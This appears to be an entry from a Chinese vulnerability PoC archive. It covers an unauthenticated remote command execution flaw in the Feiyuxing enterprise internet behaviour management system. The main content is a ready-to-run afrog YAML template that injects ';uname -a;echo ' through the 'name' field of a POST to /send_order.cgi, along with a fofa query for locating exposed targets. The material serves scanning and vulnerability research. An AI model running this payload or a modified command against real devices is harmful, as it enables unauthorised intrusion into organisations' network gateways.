---
title: 'feiyuxing-send-order-cgi-rce: 飞鱼星上网行为管理系统企业版前台RCE'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 飞鱼星上网行为管理系统企业版
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiyuxing-send-order-cgi-rce.yaml
biupoc_url: https://poc.biu.life/ti/3Wtx5nxauCcx-u_t4ghpeiyhP947Ci47uA7rK_95oSJ3hioYqIlhoWvt6Yakcvhydjz5fc6pPmhS0-ceEEtbuCRlTua_MNC9shrToLRe9XuI-G5bmDf_ng_oj9i7nn4MF4Oh6iJ2FMXjPxaW
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BC%81%E4%B8%9A%E7%89%88%E5%89%8D%E5%8F%B0RCE.md
- https://cn-sec.com/archives/2599871.html
- https://blog.csdn.net/qq_34780861/article/details/136923440
- https://blog.csdn.net/qq_39894062/article/details/137018495
- https://cn-sec.com/archives/2641439.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/feiyuxing/feiyuxing-multiple-service-gateway-rce.yaml
- https://github.com/adminlove520/vulnerability/blob/main/F3-1%E9%A3%9E%E9%B1%BC%E6%98%9F-%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-RCE.pdf
---

# feiyuxing-send-order-cgi-rce: 飞鱼星上网行为管理系统企业版前台RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/3Wtx5nxauCcx-u_t4ghpeiyhP947Ci47uA7rK_95oSJ3hioYqIlhoWvt6Yakcvhydjz5fc6pPmhS0-ceEEtbuCRlTua_MNC9shrToLRe9XuI-G5bmDf_ng_oj9i7nn4MF4Oh6iJ2FMXjPxaW) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：飞鱼星上网行为管理系统企业版
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

飞鱼星上网行为管理系统企业版前台RCE飞鱼星企业级智能上网行为管理系统企业版存在RCE漏洞。fofa: title="飞鱼星企业"

## PoC

```yaml
id: feiyuxing-send-order-cgi-rce

info:
  name: 飞鱼星上网行为管理系统企业版前台RCE
  author: free2e
  severity: high
  verified: true
  description: |-
    飞鱼星上网行为管理系统企业版前台RCE
    飞鱼星企业级智能上网行为管理系统企业版存在RCE漏洞。
    fofa: title="飞鱼星企业"
  affected: 飞鱼星企业级智能上网行为管理系统企业版
  tags: 飞鱼星、RCE
  created: 2024/05/11

rules:
  r0:
    request:
      method: POST
      path: /send_order.cgi?parameter=operation
      headers:
        Content-Type: application/json
      body: |
        {"opid":"66666666666666","name":";uname -a;echo ","type":"rest"}
    expression: |
      response.status == 200 && 
      response.raw_header.ibcontains(b'linux') &&
      response.raw_header.ibcontains(b'vrouter')
expression: r0()
```

独立文件：[`pocs/2025/2025_feiyuxing-send-order-cgi-rce-飞鱼星上网行为管理系统企业版前台rce.yaml`](../../pocs/2025/2025_feiyuxing-send-order-cgi-rce-飞鱼星上网行为管理系统企业版前台rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/feiyuxing-send-order-cgi-rce.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%A3%9E%E9%B1%BC%E6%98%9F/%E9%A3%9E%E9%B1%BC%E6%98%9F%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F%E4%BC%81%E4%B8%9A%E7%89%88%E5%89%8D%E5%8F%B0RCE.md
- https://cn-sec.com/archives/2599871.html
- https://blog.csdn.net/qq_34780861/article/details/136923440
- https://blog.csdn.net/qq_39894062/article/details/137018495
- https://cn-sec.com/archives/2641439.html
- https://github.com/ahisec/nuclei-tps/blob/main/http/vulnerabilities/feiyuxing/feiyuxing-multiple-service-gateway-rce.yaml
- https://github.com/adminlove520/vulnerability/blob/main/F3-1%E9%A3%9E%E9%B1%BC%E6%98%9F-%E4%BC%81%E4%B8%9A%E7%BA%A7%E6%99%BA%E8%83%BD%E4%B8%8A%E7%BD%91%E8%A1%8C%E4%B8%BA%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F-RCE.pdf
